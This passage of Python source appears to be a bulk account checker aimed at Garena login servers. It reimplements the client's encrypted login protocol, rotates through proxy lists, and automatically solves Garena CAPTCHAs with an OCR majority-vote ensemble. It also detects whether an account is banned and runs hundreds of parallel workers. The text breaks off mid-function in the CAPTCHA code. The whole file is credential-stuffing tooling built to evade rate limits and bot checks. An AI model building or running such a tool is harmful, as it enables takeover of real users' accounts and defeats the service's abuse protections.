import socket
import struct
import hashlib
import hmac
import requests
import os
import time
import sys
import random
import re
import unicodedata
import uuid
import atexit
import queue
import select
import threading
from concurrent.futures import ThreadPoolExecutor, as_completed
from io import BytesIO

try:
    import cv2
    import numpy as _np
except ImportError:
    cv2 = None
    _np = None

try:
    from PIL import Image, ImageFilter
except ImportError:
    Image = None
    ImageFilter = None

try:
    import ddddocr
except ImportError:
    ddddocr = None


class C:
    RESET  = "\033[0m"
    BOLD   = "\033[1m"
    DIM    = "\033[2m"
    # Foreground
    RED    = "\033[91m"
    GREEN  = "\033[92m"
    YELLOW = "\033[93m"
    BLUE   = "\033[94m"
    MAGENTA = "\033[95m"
    CYAN   = "\033[96m"
    WHITE  = "\033[97m"
    GRAY   = "\033[90m"
    # Background
    BG_GREEN  = "\033[42m"
    BG_RED    = "\033[41m"
    BG_YELLOW = "\033[43m"
    BG_BLUE   = "\033[44m"
    BG_CYAN   = "\033[46m"


def _enable_ansi():
    """Enable ANSI codes on Windows console."""
    if sys.platform == "win32":
        try:
            import ctypes
            kernel32 = ctypes.windll.kernel32
            kernel32.SetConsoleMode(kernel32.GetStdHandle(-11), 7)
        except Exception:
            pass


_enable_ansi()


def _c(color: str, text: str) -> str:
    """Wrap text in ANSI color (noop if not a tty)."""
    if not sys.stdout.isatty():
        return text
    return f"{color}{text}{C.RESET}"


def _is_yes(value) -> bool:
    """Normalize common YES/TRUE flags from mixed API payload types."""
    if isinstance(value, bool):
        return value
    if isinstance(value, (int, float)):
        return value != 0
    if isinstance(value, str):
        return value.strip().upper() in {
            "YES", "Y", "TRUE", "1", "ON", "BAN", "BANNED"
        }
    return False


def _is_banned_info(ban_info) -> bool:
    """
    Detect active banned state from `banInfo` payload.
    Avoid treating every non-empty object as banned.
    """
    if ban_info is None:
        return False
    if _is_yes(ban_info):
        return True
    if isinstance(ban_info, str):
        s = ban_info.strip().lower()
        if not s:
            return False
        if s in {"no", "none", "null", "false", "0", "ok", "unbanned", "not_banned", "not banned"}:
            return False
        return "ban" in s and "unban" not in s
    if isinstance(ban_info, dict):
        if not ban_info:
            return False
        for key in ("isBan", "isBanned", "banned", "ban", "active"):
            if key in ban_info and _is_yes(ban_info.get(key)):
                return True
        for key in ("status", "state", "banStatus"):
            v = ban_info.get(key)
            if isinstance(v, str) and v.strip().lower() in {
                "banned", "ban", "active_ban", "is_banned", "locked"
            }:
                return True

        def _norm_ts(v):
            """Normalize seconds/milliseconds unix timestamp to seconds."""
            try:
                t = int(float(v or 0))
            except Exception:
                return 0
            if t <= 0:
                return 0
            # 13 digits -> milliseconds
            if t > 10_000_000_000:
                t //= 1000
            return t

        now_ts = int(time.time())

        # Common "ban until" keys from multiple APIs.
        for key in ("endTime", "banEndTime", "expireAt", "expiredAt", "unbanTime"):
            until = _norm_ts(ban_info.get(key))
            if until > now_ts:
                return True

        # banTime + unbanTime window (kientuong returns this shape).
        ban_at = _norm_ts(ban_info.get("banTime"))
        unban_at = _norm_ts(ban_info.get("unbanTime"))
        if ban_at and unban_at and ban_at <= now_ts < unban_at:
            return True
        if ban_at and not unban_at and ban_at <= now_ts:
            return True

        return False
    if isinstance(ban_info, (list, tuple, set)):
        return any(_is_banned_info(item) for item in ban_info)
    return False


def _print_banner():
    banner = f"""
"""
    print(banner)


try:
    import requests as _requests
    _requests.packages.urllib3.disable_warnings()
    HAS_REQUESTS = True
except ImportError:
    HAS_REQUESTS = False

# â”€â”€ Server â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
HOST = "mconnect.gxx.garenanow.com"
PORT = 19000
_HOST_IP = None  # resolved lazily on first connect
_HOST_IP_lock = __import__('threading').Lock()

def _resolve_host_ip(timeout: int = 5) -> str:
    """Resolve HOST to a connectable IP. Probe DNS + known pool, then cache."""
    global _HOST_IP
    if _HOST_IP:
        return _HOST_IP
    with _HOST_IP_lock:
        if _HOST_IP:
            return _HOST_IP

        candidate_ips = []
        try:
            infos = socket.getaddrinfo(HOST, PORT, socket.AF_INET, socket.SOCK_STREAM)
            for info in infos:
                ip = info[4][0]
                if ip not in candidate_ips:
                    candidate_ips.append(ip)
        except Exception:
            pass

        known_pool = [f"103.247.205.{i}" for i in range(14, 25)]
        for ip in known_pool:
            if ip not in candidate_ips:
                candidate_ips.append(ip)

        for ip in candidate_ips:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(timeout)
                s.connect((ip, PORT))
                s.close()
                _HOST_IP = ip
                return ip
            except Exception:
                continue

        try:
            _HOST_IP = socket.gethostbyname(HOST)
        except Exception:
            _HOST_IP = HOST
        return _HOST_IP

def _make_fast_socket(timeout: int = 20):
    """Create a socket optimized for speed and fast close on Windows."""
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, struct.pack('ii', 1, 0))
    sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    sock.settimeout(timeout)
    return sock

# â”€â”€ Shared HTTP thread pool (parallel per-account HTTP fetches) â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
_HTTP_POOL      = None
_HTTP_POOL_LOCK = __import__('threading').Lock()

def _ensure_http_pool():
    global _HTTP_POOL
    if _HTTP_POOL is not None:
        return _HTTP_POOL
    with _HTTP_POOL_LOCK:
        if _HTTP_POOL is None:
            _HTTP_POOL = ThreadPoolExecutor(max_workers=500, thread_name_prefix='fc_http')
    return _HTTP_POOL


def _retry_wrap(fn, *args, max_retries=2, **kwargs):
    """Retry fn silently, return first non-empty result."""
    last = {}
    for _ in range(max_retries + 1):
        try:
            r = fn(*args, **kwargs)
            if r:
                return r
            last = r
        except Exception:
            pass
    return last


# â”€â”€ Proxy â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
_proxy_list = []   # list of (ip, port, user, password) or (ip, port, None, None)
_proxy_idx  = 0
_proxy_lock = __import__('threading').Lock()
_save_lock  = __import__('threading').Lock()
_print_lock = __import__('threading').Lock()
_QUIET_BULK = False

# Cache: (ip, port) -> 'socks5' | 'http'  (detected on first use)
_proxy_type_cache: dict = {}
_proxy_type_lock  = __import__('threading').Lock()

# â”€â”€ Connection Semaphore â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
# Gioi han so socket TCP mo dong thoi, tranh Windows het ephemeral port (WinError 10048).
# Neu chay nhieu threads, day la cai fix thuc su â”€â”€ threads co the cao tuy muon
# nhung chi toi da _MAX_CONN socket duoc ket noi cung luc.
_MAX_CONN  = 100                            # chinh soban nay neu can
_conn_sem  = __import__('threading').Semaphore(_MAX_CONN)

# Pre-connected sockets used by the Flask API. A queued socket owns one
# semaphore slot until a request consumes and closes it.
def _env_int(name: str, default: int, minimum: int, maximum: int) -> int:
    try:
        value = int(os.environ.get(name, default))
    except (TypeError, ValueError):
        value = default
    return max(minimum, min(maximum, value))


_TCP_WARM_POOL_SIZE = _env_int("CHECK_TCP_POOL_SIZE", 8, 0, 32)
_tcp_warm_queue = queue.Queue(maxsize=max(1, _TCP_WARM_POOL_SIZE))
_tcp_warm_started = False
_tcp_warm_lock = threading.Lock()
_tcp_warm_stop = threading.Event()


def _close_warm_socket(sock):
    try:
        sock.close()
    except Exception:
        pass
    _conn_sem.release()


def _tcp_warm_worker():
    """Keep one unused, connected Garena socket ready for an API request."""
    while not _tcp_warm_stop.is_set():
        if _tcp_warm_queue.full():
            _tcp_warm_stop.wait(0.1)
            continue
        if not _conn_sem.acquire(timeout=0.5):
            continue

        sock = None
        try:
            sock = _make_fast_socket(timeout=5)
            sock.connect((_resolve_host_ip(), PORT))
            if _tcp_warm_stop.is_set():
                _close_warm_socket(sock)
                return
            _tcp_warm_queue.put(sock, timeout=0.2)
        except queue.Full:
            if sock:
                _close_warm_socket(sock)
        except Exception:
            if sock:
                try:
                    sock.close()
                except Exception:
                    pass
            _conn_sem.release()
            _tcp_warm_stop.wait(1.0)


def start_tcp_warm_pool(size: int = None):
    """Start background workers that maintain pre-connected TCP sockets."""
    global _tcp_warm_started
    worker_count = _TCP_WARM_POOL_SIZE if size is None else max(0, min(32, int(size)))
    if worker_count == 0:
        return
    with _tcp_warm_lock:
        if _tcp_warm_started:
            return
        _tcp_warm_started = True
        for idx in range(worker_count):
            threading.Thread(
                target=_tcp_warm_worker,
                name=f"garena-tcp-warm-{idx + 1}",
                daemon=True,
            ).start()


def _take_warm_socket(timeout: int):
    """Return a live queued socket, or None when the pool is not ready."""
    while True:
        try:
            sock = _tcp_warm_queue.get_nowait()
        except queue.Empty:
            return None
        try:
            sock.settimeout(timeout)
            readable, _, _ = select.select([sock], [], [], 0)
            if readable and not sock.recv(1, socket.MSG_PEEK):
                _close_warm_socket(sock)
                continue
            return sock
        except Exception:
            _close_warm_socket(sock)


def stop_tcp_warm_pool():
    """Close queued sockets during a clean interpreter shutdown."""
    _tcp_warm_stop.set()
    while True:
        try:
            sock = _tcp_warm_queue.get_nowait()
        except queue.Empty:
            break
        _close_warm_socket(sock)


atexit.register(stop_tcp_warm_pool)

def load_proxies(filepath: str):
    """Load proxies from file. Formats: ip:port:user:pass  or  ip:port"""
    global _proxy_list
    proxies = []
    with open(filepath, encoding="utf-8") as f:
        for line in f:
            line = line.strip()
            if not line or line.startswith('#'): continue
            parts = line.split(':')
            if len(parts) >= 4:
                proxies.append((parts[0], int(parts[1]), parts[2], parts[3]))
            elif len(parts) >= 2:
                proxies.append((parts[0], int(parts[1]), None, None))
    _proxy_list = proxies

def _test_proxy(proxy, timeout: int = 6) -> str:
    """Quick test a proxy. Returns 'socks5', 'http', or raises exception."""
    ip, port, user, pw = proxy
    # Test SOCKS5
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(timeout)
        s.connect((ip, port))
        s.sendall(b'\x05\x01\x00')
        resp = s.recv(2)
        s.close()
        if len(resp) == 2 and resp[0] == 5 and resp[1] in (0, 2):
            return 'socks5'
    except Exception:
        pass
    # Test HTTP CONNECT
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(timeout)
        s.connect((ip, port))
        s.sendall(b'CONNECT 1.1.1.1:80 HTTP/1.1\r\nHost: 1.1.1.1:80\r\n\r\n')
        resp = s.recv(32)
        s.close()
        if b'HTTP' in resp or b'200' in resp or b'407' in resp:
            return 'http'
    except Exception:
        pass
    raise ConnectionError(f"Proxy {ip}:{port} khĂ´ng pháº£n há»“i (dead/cáº§n auth)")

def validate_proxies(print_fn=print) -> int:
    """Test all loaded proxies, remove dead ones. Returns number of live proxies."""
    global _proxy_list
    if not _proxy_list:
        return 0
    live = []
    dead = 0
    for proxy in _proxy_list:
        ip, port = proxy[0], proxy[1]
        try:
            ptype = _test_proxy(proxy, timeout=5)
            with _proxy_type_lock:
                _proxy_type_cache[(ip, port)] = ptype
            live.append(proxy)
        except Exception:
            dead += 1
    _proxy_list = live
    if dead:
        print_fn(_c(C.RED, f"  [!] {dead} proxy cháº¿t/khĂ´ng pháº£n há»“i Ä‘Ă£ bá»‹ loáº¡i bá»."))
    if not live:
        print_fn(_c(C.RED, "  [!!] KhĂ´ng cĂ³ proxy nĂ o hoáº¡t Ä‘á»™ng! Checker sáº½ dĂ¹ng káº¿t ná»‘i trá»±c tiáº¿p."))
    else:
        print_fn(_c(C.GREEN, f"  [âœ“] {len(live)} proxy hoáº¡t Ä‘á»™ng."))
    return len(live)

def _next_proxy():
    """Round-robin proxy selection (thread-safe)."""
    global _proxy_idx
    if not _proxy_list:
        return None
    with _proxy_lock:
        p = _proxy_list[_proxy_idx % len(_proxy_list)]
        _proxy_idx += 1
    return p

def _get_http_proxies(proxy):
    """Build requests proxies dict from proxy tuple.
    Uses socks5:// if the proxy was detected as SOCKS5 (or not yet probed),
    else http://.
    """
    if not proxy:
        return None
    ip, port, user, pw = proxy
    # Check cache; assume socks5 by default (high-port proxies are typically SOCKS5)
    ptype = _proxy_type_cache.get((ip, port), 'socks5')
    if ptype == 'socks5':
        if user and pw:
            url = f"socks5://{user}:{pw}@{ip}:{port}"
        else:
            url = f"socks5://{ip}:{port}"
    else:
        if user and pw:
            url = f"http://{user}:{pw}@{ip}:{port}"
        else:
            url = f"http://{ip}:{port}"
    return {"http": url, "https": url}

def _connect_via_socks5(sock, dest_host: str, dest_port: int, user=None, pw=None):
    """Perform SOCKS5 handshake on an already-connected socket. Raises on failure."""
    # Greeting: support NO_AUTH and USER/PASS
    if user and pw:
        sock.sendall(b'\x05\x02\x00\x02')
    else:
        sock.sendall(b'\x05\x01\x00')
    # Server method selection
    resp = b''
    while len(resp) < 2:
        chunk = sock.recv(2)
        if not chunk:
            raise ConnectionError("SOCKS5 proxy closed during greeting")
        resp += chunk
    if resp[0] != 5:
        raise ConnectionError(f"SOCKS5 invalid version: {resp[0]}")
    method = resp[1]
    if method == 0xFF:
        raise ConnectionError("SOCKS5 no acceptable auth method")
    # Username/password auth (sub-negotiation)
    if method == 2:
        if not (user and pw):
            raise ConnectionError("SOCKS5 proxy requires auth but no credentials provided")
        u = user.encode('utf-8')
        p = pw.encode('utf-8')
        auth_req = bytes([1, len(u)]) + u + bytes([len(p)]) + p
        sock.sendall(auth_req)
        auth_resp = b''
        while len(auth_resp) < 2:
            chunk = sock.recv(2)
            if not chunk:
                raise ConnectionError("SOCKS5 proxy closed during auth")
            auth_resp += chunk
        if auth_resp[1] != 0:
            raise ConnectionError(f"SOCKS5 auth failed: status={auth_resp[1]}")
    elif method != 0:
        raise ConnectionError(f"SOCKS5 unsupported method: {method}")
    # Connect request
    host_enc = dest_host.encode('utf-8')
    req = (b'\x05\x01\x00\x03' +
           bytes([len(host_enc)]) + host_enc +
           struct.pack('>H', dest_port))
    sock.sendall(req)
    # Connect response (at least 10 bytes)
    conn_resp = b''
    while len(conn_resp) < 10:
        chunk = sock.recv(10)
        if not chunk:
            raise ConnectionError("SOCKS5 proxy closed during connect")
        conn_resp += chunk
    if conn_resp[0] != 5:
        raise ConnectionError(f"SOCKS5 invalid response version: {conn_resp[0]}")
    if conn_resp[1] != 0:
        _socks5_errors = {
            1: 'general failure', 2: 'connection not allowed', 3: 'network unreachable',
            4: 'host unreachable', 5: 'connection refused', 6: 'TTL expired',
            7: 'command not supported', 8: 'address type not supported',
        }
        raise ConnectionError(f"SOCKS5 connect error: {_socks5_errors.get(conn_resp[1], conn_resp[1])}")


def _connect_via_proxy(proxy, dest_host: str, dest_port: int, timeout: int = 20):
    """Create a TCP socket tunneled through a proxy.
    Auto-detects SOCKS5 vs HTTP CONNECT by probing SOCKS5 first.
    Falls back to HTTP CONNECT if SOCKS5 handshake fails.
    Caches detected proxy type per (ip, port) to skip re-probing.
    """
    import base64
    ip, port, user, pw = proxy
    key = (ip, port)
    cached_type = _proxy_type_cache.get(key)

    def _try_socks5():
        s = _make_fast_socket(timeout)
        s.connect((ip, port))
        _connect_via_socks5(s, dest_host, dest_port, user, pw)
        return s

    def _try_http_connect():
        s = _make_fast_socket(timeout)
        s.connect((ip, port))
        connect_line = f"CONNECT {dest_host}:{dest_port} HTTP/1.1\r\nHost: {dest_host}:{dest_port}\r\n"
        if user and pw:
            cred = base64.b64encode(f"{user}:{pw}".encode()).decode()
            connect_line += f"Proxy-Authorization: Basic {cred}\r\n"
        connect_line += "\r\n"
        s.sendall(connect_line.encode())
        resp = b''
        while b'\r\n\r\n' not in resp:
            chunk = s.recv(4096)
            if not chunk:
                raise ConnectionError("Proxy closed connection")
            resp += chunk
        status_line = resp.split(b'\r\n')[0].decode(errors='replace')
        if '200' not in status_line:
            s.close()
            raise ConnectionError(f"Proxy CONNECT failed: {status_line}")
        return s

    # Use cached type if known
    if cached_type == 'socks5':
        return _try_socks5()
    if cached_type == 'http':
        return _try_http_connect()

    # Auto-detect: try SOCKS5 first
    try:
        s = _try_socks5()
        with _proxy_type_lock:
            _proxy_type_cache[key] = 'socks5'
        return s
    except Exception:
        pass
    # Fallback: HTTP CONNECT
    s = _try_http_connect()
    with _proxy_type_lock:
        _proxy_type_cache[key] = 'http'
    return s

# â”€â”€ Protocol constants â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
CLIENT_PLATFORM_ANDROID = 17
CLIENT_VERSION          = 283
CLIENT_TYPE             = 4352
CMD_LOGIN_PREPARE       = 256
CMD_LOGIN               = 257
CMD_LOGIN_INFO_GET      = 276
CMD_SESSION_TOKEN_GET   = 278
CMD_USER_BASIC_INFO_LIST_GET = 289
CMD_USER_FULL_INFO_LIST_GET  = 291
CMD_USER_GPP_INFO_LIST_GET   = 337
CMD_USER_ACCOUNT_INFO_GET    = 342
CMD_SSO_KEY_GET         = 442
CMD_APP_OAUTH_LOGIN     = 439
CMD_FB_USER_INFO_GET    = 467
CMD_C2S_REQUEST         = 2
LIEN_QUAN_APP_ID        = 100054
ROV_TH_APP_ID           = 100055
FC_MOBILE_VN_APP_ID     = 100155
DF_GARENA_CLIENT_ID     = 100151
PACKET_VERSION          = (CLIENT_PLATFORM_ANDROID << 24) + CLIENT_VERSION

CLIENT_ID_MASK = 4354
_pkt_counter   = random.randint(0, 0x3FFFFF)

def _next_id() -> int:
    global _pkt_counter
    _pkt_counter = (_pkt_counter + 1) & 0x7FFFFFFF
    return CLIENT_ID_MASK | _pkt_counter

# â”€â”€ XTEA-CBC (little-endian blocks, matching Android JNI libcrypt.so) â”€â”€â”€â”€â”€â”€â”€â”€
_XTEA_DELTA  = 0x9E3779B9
_XTEA_ROUNDS = 32

def _mix(v: int) -> int:
    """((v << 4) ^ (v >> 5)) truncated to 32 bits, matching C uint32_t shift."""
    return ((v << 4) & 0xFFFFFFFF) ^ (v >> 5)

def _xtea_enc_block(v0: int, v1: int, key: bytes):
    k = struct.unpack('<4I', key)
    s = 0
    for _ in range(_XTEA_ROUNDS):
        v0 = (v0 + (((_mix(v1) + v1) & 0xFFFFFFFF) ^ ((s + k[s & 3]) & 0xFFFFFFFF))) & 0xFFFFFFFF
        s  = (s + _XTEA_DELTA) & 0xFFFFFFFF
        v1 = (v1 + (((_mix(v0) + v0) & 0xFFFFFFFF) ^ ((s + k[(s >> 11) & 3]) & 0xFFFFFFFF))) & 0xFFFFFFFF
    return v0, v1

def _xtea_dec_block(v0: int, v1: int, key: bytes):
    k = struct.unpack('<4I', key)
    s = (_XTEA_DELTA * _XTEA_ROUNDS) & 0xFFFFFFFF
    for _ in range(_XTEA_ROUNDS):
        v1 = (v1 - (((_mix(v0) + v0) & 0xFFFFFFFF) ^ ((s + k[(s >> 11) & 3]) & 0xFFFFFFFF))) & 0xFFFFFFFF
        s  = (s - _XTEA_DELTA) & 0xFFFFFFFF
        v0 = (v0 - (((_mix(v1) + v1) & 0xFFFFFFFF) ^ ((s + k[s & 3]) & 0xFFFFFFFF))) & 0xFFFFFFFF
    return v0, v1

def xtea_encrypt(data: bytes, key: bytes) -> bytes:
    """XTEA-CBC encrypt matching libcrypt.so: [E(R)][CBC blocks][check block]
    - First 8 bytes = E_ECB(R) where R is random
    - CBC uses E(R) as the initial chaining value
    - Check block = E_ECB(last_CT ^ (R + sum_of_all_PT_blocks)), 64-bit LE addition
    """
    pad  = 8 - len(data) % 8
    data = data + bytes([pad] * pad)

    # Generate random R, encrypt it as first output block
    R = struct.unpack('<Q', os.urandom(8))[0]
    R_bytes = struct.pack('<Q', R)
    enc_R = struct.pack('<2I', *_xtea_enc_block(*struct.unpack('<2I', R_bytes), key))

    # CBC encrypt with E(R) as initial chain value
    prev = enc_R
    out  = bytearray(enc_R)       # first 8 bytes = E(R)
    pt_sum = R                    # accumulate R + all PT blocks
    last_ct = enc_R
    for i in range(0, len(data), 8):
        pt_block = data[i:i+8]
        pt_sum = (pt_sum + struct.unpack('<Q', pt_block)[0]) & 0xFFFFFFFFFFFFFFFF
        blk  = bytes(a ^ b for a, b in zip(pt_block, prev))
        v0, v1 = _xtea_enc_block(*struct.unpack('<2I', blk), key)
        prev = struct.pack('<2I', v0, v1)
        last_ct = prev
        out.extend(prev)

    # Check block = E_ECB(last_CT ^ pt_sum)
    last_ct_val = struct.unpack('<Q', last_ct)[0]
    check_input = last_ct_val ^ pt_sum
    check_bytes = struct.pack('<Q', check_input)
    check_enc = struct.pack('<2I', *_xtea_enc_block(*struct.unpack('<2I', check_bytes), key))
    out.extend(check_enc)
    return bytes(out)

def xtea_decrypt(data: bytes, key: bytes) -> bytes:
    """XTEA-CBC decrypt. Format: [E(R)][CBC blocks][check block]. Strip check, use E(R) as IV."""
    if len(data) < 24 or len(data) % 8 != 0:
        return data
    iv   = data[:8]             # E(R) â€” used as CBC chain start
    body = data[8:-8]           # CBC ciphertext (strip check block)
    out  = bytearray()
    prev = iv
    for i in range(0, len(body), 8):
        blk  = body[i:i+8]
        v0, v1 = _xtea_dec_block(*struct.unpack('<2I', blk), key)
        plain = bytes(a ^ b for a, b in zip(struct.pack('<2I', v0, v1), prev))
        out.extend(plain)
        prev = blk
    # Strip PKCS7 padding
    if out:
        pad = out[-1]
        if 1 <= pad <= 8 and all(b == pad for b in out[-pad:]):
            out = out[:-pad]
    return bytes(out)

# â”€â”€ Minimal protobuf encode/decode â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
def _varint_enc(n: int) -> bytes:
    out = bytearray()
    while n > 0x7F:
        out.append((n & 0x7F) | 0x80)
        n >>= 7
    out.append(n & 0x7F)
    return bytes(out)

def _pf_varint(tag: int, n: int) -> bytes:
    return _varint_enc((tag << 3) | 0) + _varint_enc(n)

def _pf_bytes(tag: int, b: bytes) -> bytes:
    return _varint_enc((tag << 3) | 2) + _varint_enc(len(b)) + b

def _pf_str(tag: int, s: str) -> bytes:
    return _pf_bytes(tag, s.encode('utf-8'))

def _proto_decode(data: bytes) -> dict:
    fields = {}
    pos = 0
    while pos < len(data):
        try:
            key = 0; shift = 0
            while True:
                b = data[pos]; pos += 1
                key |= (b & 0x7F) << shift
                if not (b & 0x80): break
                shift += 7
            fn, wt = key >> 3, key & 7
            if wt == 0:
                val = 0; shift = 0
                while True:
                    b = data[pos]; pos += 1
                    val |= (b & 0x7F) << shift
                    if not (b & 0x80): break
                    shift += 7
                fields[fn] = val
            elif wt == 2:
                ln = 0; shift = 0
                while True:
                    b = data[pos]; pos += 1
                    ln |= (b & 0x7F) << shift
                    if not (b & 0x80): break
                    shift += 7
                fields[fn] = data[pos:pos+ln]
                pos += ln
            else:
                break
        except IndexError:
            break
    return fields

# â”€â”€ TCP framing â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
def _build_frame(cmd: int, body: bytes) -> bytes:
    """Wire format: [4B LE total] [2B BE header_len] [ClientPacketHeader proto] [body proto]"""
    hdr = (
        _pf_varint(1, PACKET_VERSION)   +   # version
        _pf_varint(2, _next_id())       +   # id
        _pf_varint(3, CMD_C2S_REQUEST)  +   # command_type
        _pf_varint(4, cmd)              +   # command
        _pf_varint(6, int(time.time()))     # timestamp
    )
    payload = struct.pack('>H', len(hdr)) + hdr + body
    return struct.pack('<I', len(payload)) + payload

def _recvall(sock, n: int) -> bytes:
    buf = b''
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            raise ConnectionError("Connection dropped")
        buf += chunk
    return buf

def _recv_frame(sock) -> tuple:
    """Returns (header_fields_dict, body_bytes)"""
    size    = struct.unpack('<I', _recvall(sock, 4))[0]
    payload = _recvall(sock, size)
    hdr_len = struct.unpack('>H', payload[:2])[0]
    hdr     = _proto_decode(payload[2:2+hdr_len])
    body    = payload[2+hdr_len:]
    return hdr, body

def _recv_cmd_frame(sock, target_cmd: int, max_tries: int = 5) -> tuple:
    """Read frames until target command is found (skip spontaneous pushes)."""
    last_hdr, last_body = {5: -1}, b''
    for _ in range(max_tries):
        hdr, body = _recv_frame(sock)
        last_hdr, last_body = hdr, body
        if hdr.get(4, 0) == target_cmd:
            return hdr, body
    return last_hdr, last_body

# â”€â”€ Login messages â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
def _account_type(account: str) -> int:
    if account.isdigit():
        return 3   # ACCOUNT_MOBILE
    if '@' in account:
        return 2   # ACCOUNT_EMAIL
    try:
        int(account)
        return 0   # ACCOUNT_UID
    except ValueError:
        return 1   # ACCOUNT_USERNAME

def _build_login_prepare(account: str, rand_key: bytes, captcha_key: str = "", captcha: str = "") -> bytes:
    inner = (
        _pf_varint(1, 0)                      +  # auth_type = AUTH_PASSWORD
        _pf_varint(2, _account_type(account)) +  # account_type
        _pf_str(3, account)                   +  # account
        _pf_varint(4, CLIENT_TYPE)            +  # client_type
        _pf_varint(5, CLIENT_VERSION)            # client_version
    )
    if captcha_key:
        inner += _pf_str(7, captcha_key)
    if captcha:
        inner += _pf_str(8, captcha)
        
    enc = xtea_encrypt(inner, rand_key)
    return _pf_bytes(1, rand_key) + _pf_bytes(2, enc)

def _solve_garena_captcha(proxy_dict=None):
    """Generate key, download image and solve using ensemble (4 methods + majority vote)."""
    if ddddocr is None:
        return "", ""
    
    captcha_key = str(uuid.uuid4()).replace("-", "")
    url = f"http://captcha.garena.com/image?key={captcha_key}"
    if not _QUIET_BULK:
        with _print_lock:
            print(_c(C.YELLOW, f"  [+] CAPTCHA URL: {url}"))
    
    try:
        resp = _requests.get(url, proxies=proxy_dict, timeout=5, verify=False)
        if resp.status_code != 200:
            return "", ""
        
        content = resp.content
        
        if cv2 is not None and _np is not None:
            try:
                from collections import Counter
                nparr = _np.frombuffer(content, _np.uint8)
                img_color = cv2.imdecode(nparr, cv2.IMREAD_COLOR)
                
                # Resize 3x de tang do chinh xac OCR
                img_color = cv2.resize(img_color, (0, 0), fx=3, fy=3,
                                       interpolation=cv2.INTER_CUBIC)
                img_gray = cv2.cvtColor(img_color, cv2.COLOR_BGR2GRAY)
                
                ocr = ddddocr.DdddOcr(show_ad=False, beta=True)
                results = []
                
                # Phuong phap 1: Anh goc mau (khong xu ly)
                _, buf1 = cv2.imencode('.png', img_color)
                r1 = ocr.classification(buf1.tobytes())
                results.append(re.sub(r'[^A-Z0-9]', '', r1.upper()))
                
                # Phuong phap 2: HSV mask mau xanh lam (100-130)
                hsv = cv2.cvtColor(img_color, cv2.COLOR_BGR2HSV)
                mask = cv2.inRange(hsv, _np.array([90, 50, 50]), _np.array([130, 255, 255]))
                final2 = cv2.bitwise_not(mask)
                _, buf2 = cv2.imencode('.png', final2)
                r2 = ocr.classification(buf2.tobytes())
                results.append(re.sub(r'[^A-Z0-9]', '', r2.upper()))
                
                # Phuong phap 3: Adaptive Threshold (tot voi nhieu duong ke)
                blur = cv2.GaussianBlur(img_gray, (3, 3), 0)
                thresh3 = cv2.adaptiveThreshold(blur, 255,
                                                cv2.ADAPTIVE_THRESH_GAUSSIAN_C,
                                                cv2.THRESH_BINARY_INV, 15, 6)
                final3 = cv2.bitwise_not(thresh3)
                _, buf3 = cv2.imencode('.png', final3)
                r3 = ocr.classification(buf3.tobytes())
                results.append(re.sub(r'[^A-Z0-9]', '', r3.upper()))
                
                # Phuong phap 4: Otsu Threshold
                _, thresh4 = cv2.threshold(img_gray, 0, 255,
                                           cv2.THRESH_BINARY_INV + cv2.THRESH_OTSU)
                final4 = cv2.bitwise_not(thresh4)
                _, buf4 = cv2.imencode('.png', final4)
                r4 = ocr.classification(buf4.tobytes())
                results.append(re.sub(r'[^A-Z0-9]', '', r4.upper()))
                
                # Lay ket qua xuat hien nhieu nhat (majority vote)
                valid = [r for r in results if len(r) >= 5]
                if valid:
                    res = Counter(valid).most_common(1)[0][0]
                else:
                    res = Counter(results).most_common(1)[0][0]
                
                return captcha_key, res
            except Exception:
                pass
        
        # Fallback: Pillow neu khong co OpenCV
        if Image is not None:
            try:
                img = Image.open(BytesIO(content)).convert('L')
